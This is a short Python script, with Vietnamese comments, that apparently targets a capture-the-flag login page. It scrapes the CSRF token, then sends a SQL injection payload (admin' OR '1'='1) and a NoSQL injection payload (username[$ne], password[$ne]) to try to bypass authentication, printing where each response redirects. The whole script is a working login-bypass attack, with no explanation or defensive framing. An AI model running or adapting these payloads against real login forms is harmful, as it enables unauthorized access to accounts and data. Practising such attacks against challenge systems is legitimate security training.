import requests
URL = "https://teleleak.umbccd.net/login"
s = requests.Session()
csrf = s.get(URL).text.split('name="_csrf" value="')[1].split('"')[0]

# Thử SQL Injection
r1 = s.post(URL, data={"username": "admin' OR '1'='1", "password": "0", "_csrf": csrf}, allow_redirects=False)
print("SQLi Result:", r1.headers.get("Location"))

# Thử NoSQL Injection
r2 = s.post(URL, data={"username[$ne]": "nobody", "password[$ne]": "0", "_csrf": csrf}, allow_redirects=False)
print("NoSQLi Result:", r2.headers.get("Location"))